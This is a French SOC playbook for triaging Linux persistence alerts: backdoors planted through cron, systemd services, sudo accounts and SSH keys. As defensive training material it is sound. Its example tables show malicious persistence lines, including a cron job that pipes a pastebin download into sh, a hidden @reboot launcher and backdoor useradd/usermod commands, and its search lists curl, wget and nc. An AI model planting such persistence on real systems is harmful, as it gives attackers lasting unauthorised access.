# Playbook 23 — Persistance Linux (cron, systemd, compte, clé SSH)

L'alerte signale une modification d'un mécanisme de **persistance** Linux : une **crontab** ou un **service systemd** créé ou modifié, un **compte** ajouté au groupe `sudo`, une **clé SSH** ajoutée à `authorized_keys`. L'attaquant s'assure de **revenir**, même après un redémarrage ou la suppression de son malware.

| Élément | Valeur |
|:--|:--|
| **Exemples d'alertes** | « Crontab modified », « New systemd service », « User added to sudo group », « authorized_keys modified » |
| **Sources** | auditd (règles sur les fichiers), `auth.log` (`useradd`, `usermod`), syslog (exécutions cron), `systemctl` |
| **MITRE ATT&CK** | T1053.003 (cron), T1543.002 (systemd), T1136.001 (compte local), T1098.004 (clés SSH) |
| **Gravité par défaut** | **High** |

---

## Étape 1 — Identifier le mécanisme

| Mécanisme | Emplacements | Détection |
|:--|:--|:--|
| **Cron** | `/etc/crontab`, `/etc/cron.d/*`, `/var/spool/cron/crontabs/<user>` | `ausearch -i -x crontab`, `ausearch -i -f /etc/cron` |
| **systemd** | `/etc/systemd/system/*.service`, `/lib/systemd/system/*.service` | `ausearch -i -f /etc/systemd`, `systemctl enable` |
| **Compte backdoor** | `/etc/passwd`, groupe `sudo` / `wheel` | `grep -E 'useradd\|usermod' /var/log/auth.log` |
| **Clé SSH** | `~/.ssh/authorized_keys` de chaque utilisateur | `ausearch -i -f authorized_keys` (règle `-w … -p wa`) |
| **Persistance applicative** | Plugin, web shell dans l'application | Logs **web** (invisible côté Linux) : playbook [25](25-Playbook_Web_shell.md) |

---

## Étape 2 — Lire ce qui a été ajouté

### Cron

```bash
ls /var/spool/cron/crontabs
sudo crontab -l -u <user>
cat /etc/crontab /etc/cron.d/*
```

```spl
index=* sourcetype=syslog ("CRON" OR "cron")
| search ("python" OR "perl" OR "ruby" OR ".sh" OR "bash" OR "nc" OR "curl" OR "wget")
| table _time, host, _raw
```

| Ligne cron | Interprétation |
|:--|:--|
| `0 2 * * * /opt/backup.sh` | Sauvegarde nocturne : légitime |
| `*/5 * * * * /tmp/pnr5433sw.sh` | Script **aléatoire** dans `/tmp` toutes les 5 min : **malveillant** |
| `@reboot nohup /home/u/.cache/.x > /dev/null 2>&1 &` | Malware relancé au démarrage, **dossier caché**, sortie masquée |
| `*/10 * * * * (curl https://pastebin.com/raw/…) \| sh` | Le malware **se réinstalle** tout seul |

### systemd

```bash
ausearch -i -f /etc/systemd | grep -E "name=|proctitle"
systemctl cat <service>
```

| Signal | Exemple |
|:--|:--|
| Service **nouveau** au nom crédible | `cloud-online.service`, `system-update.service` |
| `ExecStart` vers `/tmp`, un dossier caché ou un binaire inconnu | `ExecStart=/usr/bin/cloud-online` (malware déguisé) |
| Description qui imite un service légitime | `Description=Initial cloud-online job` |

### Compte et clé SSH

| Signal | Exemple |
|:--|:--|
| Nouveau compte avec **shell** et groupe **sudo** | `useradd -m -s /bin/bash support` puis `usermod -aG sudo support` |
| `authorized_keys` modifié par **root** ou par un shell lancé depuis une session suspecte | `proctitle=bash`, `uid=root`, `name=/home/user/.ssh/authorized_keys` |

> [!NOTE]
> `echo "ssh-ed25519 …" >> authorized_keys` est invisible en tant que commande (`echo` est un *builtin*) : seule une règle auditd sur le **fichier** le détecte.

---

## Étape 3 — Qui a créé la persistance, et quand ?

Remonter le processus (`ausearch -i --pid <ppid>`) : session SSH compromise, reverse shell, application web ? Croiser avec `auth.log` (connexions) et les alertes récentes sur la machine.

---

## Étape 4 — La persistance a-t-elle servi ?

| Vérification | Méthode |
|:--|:--|
| Le script cron s'exécute-t-il ? | syslog `CRON … CMD (…)` |
| Le service tourne-t-il ? | `systemctl status <service>`, processus actif |
| Le compte s'est-il connecté ? | `grep "Accepted" /var/log/auth.log \| grep <compte>` |
| La clé a-t-elle servi ? | `Accepted publickey for <user>` depuis une IP inconnue |

---

## Vrai ou faux positif ?

| True Positive si… | False Positive si… |
|:--|:--|
| Script dans `/tmp` ou dossier caché, nom aléatoire | Tâche d'administration documentée (sauvegarde, rotation de logs) |
| `curl \| sh`, `nc`, `perl` dans une crontab | Paquet installé qui crée son service officiel |
| Compte ou clé ajoutés sans ticket, depuis une session suspecte | Onboarding d'un admin, clé ajoutée par l'IT |

---

## Les IOC à relever

Fichier modifié (chemin), contenu ajouté (ligne cron, `ExecStart`, clé publique, compte), processus et compte responsables, heure, IP de la session d'origine.

---

## Escalader

Persistance malveillante confirmée : **escalade**. Supprimer une seule persistance ne suffit pas : l'attaquant en pose souvent **plusieurs**, et l'accès initial reste à trouver.

---

## Vu dans le cours

| Cours | Ce qu'on y a vu |
|:--|:--|
| [10.8 — Cron et systemd](../01-Cours/10-Linux_Security_Monitoring/10.8-Startup_Persistence.md) | APT29 (`@reboot` dans un dossier caché), Rocke (`curl pastebin \| sh`), Sandworm (`cloud-online.service`) |
| [10.9 — Persistance par les comptes](../01-Cours/10-Linux_Security_Monitoring/10.9-Account_Persistence.md) | Compte `support` dans `sudo`, clé SSH backdoor, plugin WordPress |
| [13.3 — Alerte Linux](../01-Cours/13-SIEM_Triage_for_SOC/13.3-Linux_Logs.md) | Recherche des crons suspects dans syslog |

---

> [!TIP]
> **À retenir**
> - Quatre mécanismes : **cron**, **systemd**, **compte sudo**, **clé SSH** (plus la persistance **applicative**).
> - Signaux : `/tmp`, dossier caché, nom aléatoire, `@reboot`, `*/N`, `curl | sh`.
> - `authorized_keys` se surveille par une **règle auditd sur le fichier**, pas sur la commande.
